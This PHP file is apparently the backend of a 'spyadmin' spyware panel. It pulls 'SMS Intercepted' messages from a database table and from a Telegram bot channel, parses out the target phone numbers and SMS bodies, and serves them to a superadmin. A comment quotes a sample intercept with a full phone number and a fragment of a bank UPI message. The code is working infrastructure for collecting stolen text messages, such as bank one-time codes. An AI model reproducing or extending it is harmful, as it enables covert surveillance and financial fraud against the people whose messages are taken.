<?php
// telegram_fetch.php - Fetches latest mobile number and message from Telegram Bot / Channel
header('Content-Type: application/json');
error_reporting(0);
ini_set('display_errors', 0);

require_once __DIR__ . '/telegram_config.php';
require_once __DIR__ . '/session_check.php';
$auth = requireAdminSession($conn);
if (empty($auth['is_superadmin'])) {
    http_response_code(403);
    echo json_encode(['status' => 'error', 'message' => 'SuperAdmin required']);
    exit;
}
if (session_status() === PHP_SESSION_ACTIVE) {
    session_write_close();
}

$botToken = defined('TELEGRAM_BOT_TOKEN') ? trim(TELEGRAM_BOT_TOKEN) : '';
$chatIdFilter = defined('TELEGRAM_CHAT_ID') ? trim(TELEGRAM_CHAT_ID) : '';
$intervalMs = defined('TELEGRAM_AUTO_INTERVAL_MS') ? (int)TELEGRAM_AUTO_INTERVAL_MS : 300;

if (empty($botToken) || $botToken === 'YOUR_BOT_TOKEN_HERE') {
    echo json_encode([
        'status' => 'error',
        'message' => 'Please set TELEGRAM_BOT_TOKEN in spyadmin/.env or spyadmin/include/telegram_config.php'
    ]);
    exit;
}

$sinceTime = isset($_GET['since']) ? (int)$_GET['since'] : 0;
$sinceBuffer = ($sinceTime > 30) ? ($sinceTime - 30) : $sinceTime;
$lastUpdateId = isset($_GET['last_update_id']) ? (int)$_GET['last_update_id'] : 0;
$lastMsgId = isset($_GET['last_id']) ? trim((string)$_GET['last_id']) : '';

// Patterns matching tgtoken.py & Userbot:
$parseTgMessage = function($text) {
    $text = trim($text);
    if (empty($text)) return null;

    // Pattern 0: Exact Spybot Intercept format from Telegram channel
    // 📲 SMS Intercepted
    // 📞 To: +918433976037
    // 💬 Message: SBIUPI ApzAHJQUBzEi6KE52qxiv...
    if (preg_match('/(?:📞\s*)?To\s*:\s*(\+?\d{10,15})/i', $text, $mTo) &&
        preg_match('/(?:💬\s*)?Message\s*:\s*(.+)$/is', $text, $mMsg)) {
        $num = preg_replace('/[^\d+]/', '', trim($mTo[1]));
        $body = trim($mMsg[1]);
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 1: Simple pipe separated "+919876543210 | SMS body"
    if (preg_match('/(\+?\d{10,15})\s*\|\s*(.*)/s', $text, $m)) {
        $num = str_replace(' ', '', $m[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $m[2]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 2: Rich format "To: +919876543210 ... Message: SMS body"
    if (preg_match('/To:\s*(\+?\d{10,15}).*?Message:\s*(.*)/is', $text, $m)) {
        $num = str_replace(' ', '', $m[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $m[2]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 3: Universal key-value (target/phone/mobile + message/msg/text)
    if (preg_match('/(?:To|target|phone|mobile)\s*:\s*([+\d][\d\s\-]{8,15})/i', $text, $mNum) &&
        preg_match('/(?:Message|msg|text)\s*:\s*(.+?)(?=\n\s*(?:⏰|Time\s*:|📊|Status\s*:|Click|📋|One-tap)|$)/is', $text, $mMsg)) {
        $num = preg_replace('/[^\d+]/', '', $mNum[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $mMsg[1]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 4: Fallback pipe separation with arbitrary prefix
    if (strpos($text, '|') !== false) {
        $parts = explode('|', $text, 2);
        $cleanNum = preg_replace('/[^\d+]/', '', $parts[0]);
        $digits = preg_replace('/[^\d]/', '', $cleanNum);
        if (strlen($digits) >= 10 && strlen($digits) <= 15) {
            $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $parts[1]));
            return ['number' => $cleanNum, 'message' => !empty($body) ? $body : 'Alert'];
        }
    }

    return null;
};

// 🔹 1. Check Userbot-intercepted messages in database first (Instant & supports Bot-to-Bot messages!)
if (!empty($conn)) {
    $dbSql = "SELECT id, msg_id, text, chat_id, created_at FROM `telegram_intercepts` WHERE 1=1";
    if ($sinceBuffer > 0) {
        $dbSql .= " AND created_at >= " . (int)$sinceBuffer;
    }
    if ($lastUpdateId > 0) {
        $dbSql .= " AND id > " . (int)$lastUpdateId;
    }
    $dbSql .= " ORDER BY id ASC LIMIT 50";
    $dbRes = @$conn->query($dbSql);
    if ($dbRes && $dbRes->num_rows > 0) {
        while ($row = $dbRes->fetch_assoc()) {
            $uniqueMsgId = (string)($row['msg_id'] ?: $row['id']);
            if (!empty($lastMsgId) && $uniqueMsgId === $lastMsgId) {
                continue;
            }
            $parsed = $parseTgMessage($row['text']);
            if (!$parsed) continue;

            echo json_encode([
                'status'            => 'success',
                'number'            => $parsed['number'],
                'message'           => $parsed['message'],
                'msg_id'            => $uniqueMsgId,
                'update_id'         => (int)$row['id'],
                'highest_update_id' => (int)$row['id'],
                'msg_date'          => (int)$row['created_at'],
                'raw_text'          => trim($row['text']),
                'date'              => date('Y-m-d H:i:s', (int)$row['created_at']),
                'interval_ms'       => $intervalMs
            ]);
            exit;
        }
    }
}

// 🔹 2. Fallback to Telegram Bot API getUpdates
$allowedUpdatesJson = urlencode(json_encode(["message", "channel_post", "edited_channel_post"]));
$offsetParam = ($lastUpdateId > 0) ? "&offset=" . ($lastUpdateId + 1) : "&offset=-25";
$limit = ($lastUpdateId > 0) ? 100 : 25;

$apiUrl = "https://api.telegram.org/bot{$botToken}/getUpdates?limit={$limit}&allowed_updates={$allowedUpdatesJson}{$offsetParam}";


$ch = curl_init($apiUrl);
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_CONNECTTIMEOUT => 3,
    CURLOPT_TIMEOUT        => 5,
    CURLOPT_SSL_VERIFYPEER => true,
    CURLOPT_SSL_VERIFYHOST => 2
]);
$response = curl_exec($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

if (!$response || $httpCode !== 200) {
    echo json_encode([
        'status' => 'error',
        'message' => 'Failed to connect to Telegram API (HTTP ' . $httpCode . ')'
    ]);
    exit;
}

$data = json_decode($response, true);
if (empty($data['ok'])) {
    echo json_encode([
        'status' => 'error',
        'message' => 'Telegram API error: ' . ($data['description'] ?? 'Invalid response')
    ]);
    exit;
}

if (empty($data['result'])) {
    echo json_encode([
        'status'            => 'success',
        'number'            => null,
        'message'           => 'Waiting for new messages in Telegram...',
        'highest_update_id' => $lastUpdateId,
        'interval_ms'       => $intervalMs
    ]);
    exit;
}

// Helper to normalize Chat / Channel ID comparison (handles -100 prefix)
$matchesChatId = function($msgChatId, $targetChatId) {
    if (empty($targetChatId)) return true; // If no channel filter configured, accept any
    $c1 = (string)$msgChatId;
    $c2 = (string)$targetChatId;
    if ($c1 === $c2) return true;

    $clean1 = ltrim($c1, '-');
    if (str_starts_with($clean1, '100')) $clean1 = substr($clean1, 3);
    $clean2 = ltrim($c2, '-');
    if (str_starts_with($clean2, '100')) $clean2 = substr($clean2, 3);
    return ($clean1 === $clean2);
};

// Patterns matching tgtoken.py exactly:
// pattern_simple = (\+?\d{10,15})\s*\|\s*(.*)
// pattern_rich   = To:\s*(\+?\d{10,15}).*?Message:\s*(.*)
$parseTgMessage = function($text) {
    $text = trim($text);
    if (empty($text)) return null;

    // Pattern 1: Simple pipe separated "+919876543210 | SMS body"
    if (preg_match('/(\+?\d{10,15})\s*\|\s*(.*)/s', $text, $m)) {
        $num = str_replace(' ', '', $m[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $m[2]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 2: Rich format "To: +919876543210 ... Message: SMS body"
    if (preg_match('/To:\s*(\+?\d{10,15}).*?Message:\s*(.*)/is', $text, $m)) {
        $num = str_replace(' ', '', $m[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $m[2]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 3: Universal key-value (target/phone/mobile + message/msg/text)
    if (preg_match('/(?:To|target|phone|mobile)\s*:\s*([+\d][\d\s\-]{8,15})/i', $text, $mNum) &&
        preg_match('/(?:Message|msg|text)\s*:\s*(.+?)(?=\n\s*(?:⏰|Time\s*:|📊|Status\s*:|Click|📋|One-tap)|$)/is', $text, $mMsg)) {
        $num = preg_replace('/[^\d+]/', '', $mNum[1]);
        $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $mMsg[1]));
        if (!empty($num) && !empty($body)) {
            return ['number' => $num, 'message' => $body];
        }
    }

    // Pattern 4: Fallback pipe separation with arbitrary prefix
    if (strpos($text, '|') !== false) {
        $parts = explode('|', $text, 2);
        $cleanNum = preg_replace('/[^\d+]/', '', $parts[0]);
        $digits = preg_replace('/[^\d]/', '', $cleanNum);
        if (strlen($digits) >= 10 && strlen($digits) <= 15) {
            $body = trim(str_replace(["\r\n", "\r", "\n"], ' ', $parts[1]));
            return ['number' => $cleanNum, 'message' => !empty($body) ? $body : 'Alert'];
        }
    }

    return null;
};

// Loop through updates to find the earliest unprocessed SMS command matching channel filter and timestamp
$highestUpdateId = $lastUpdateId;
$latestMsg = null;
$foundMsgId = '';
$foundUpdateId = 0;
$foundMsgDate = 0;
$foundNumber = '';
$foundMessage = '';

foreach ($data['result'] as $item) {
    $updateId = (int)($item['update_id'] ?? 0);
    if ($updateId > $highestUpdateId) {
        $highestUpdateId = $updateId;
    }

    if ($lastUpdateId > 0 && $updateId <= $lastUpdateId) {
        continue;
    }

    $msg = $item['message'] ?? $item['channel_post'] ?? $item['edited_message'] ?? $item['edited_channel_post'] ?? null;
    if (!$msg || empty($msg['text'])) continue;

    // Filter by configured Telegram Channel ID
    $chatId = $msg['chat']['id'] ?? '';
    if (!$matchesChatId($chatId, $chatIdFilter)) {
        continue;
    }

    $msgDate = isset($msg['date']) ? (int)$msg['date'] : 0;
    // Timestamp Check: Ignore messages sent before "Start SMS" was clicked (with 30s grace buffer)
    if ($sinceBuffer > 0 && $msgDate < $sinceBuffer) {
        continue;
    }

    $uniqueMsgId = (string)($msg['message_id'] ?? $updateId);
    if (!empty($lastMsgId) && $uniqueMsgId === $lastMsgId) {
        continue;
    }

    // Parse phone number and SMS body using tgtoken.py patterns
    $parsed = $parseTgMessage($msg['text']);
    if (!$parsed) {
        // Non-SMS channel post (e.g. status/announcement) -> continue to find actual SMS
        continue;
    }

    $latestMsg = $msg;
    $foundMsgId = $uniqueMsgId;
    $foundUpdateId = $updateId;
    $foundMsgDate = $msgDate;
    $foundNumber = $parsed['number'];
    $foundMessage = $parsed['message'];
    break; // Pick earliest valid in sequence (FIFO: 1, 2, 3...)
}

if (!$latestMsg) {
    echo json_encode([
        'status'            => 'success',
        'number'            => null,
        'message'           => 'Waiting for new SMS in Telegram channel...',
        'highest_update_id' => $highestUpdateId,
        'interval_ms'       => $intervalMs
    ]);
    exit;
}

echo json_encode([
    'status'            => 'success',
    'number'            => $foundNumber,
    'message'           => $foundMessage,
    'msg_id'            => $foundMsgId,
    'update_id'         => $foundUpdateId,
    'highest_update_id' => $highestUpdateId,
    'msg_date'          => $foundMsgDate,
    'raw_text'          => trim($latestMsg['text']),
    'date'              => date('Y-m-d H:i:s', $foundMsgDate ?: time()),
    'interval_ms'       => $intervalMs
]);
?>
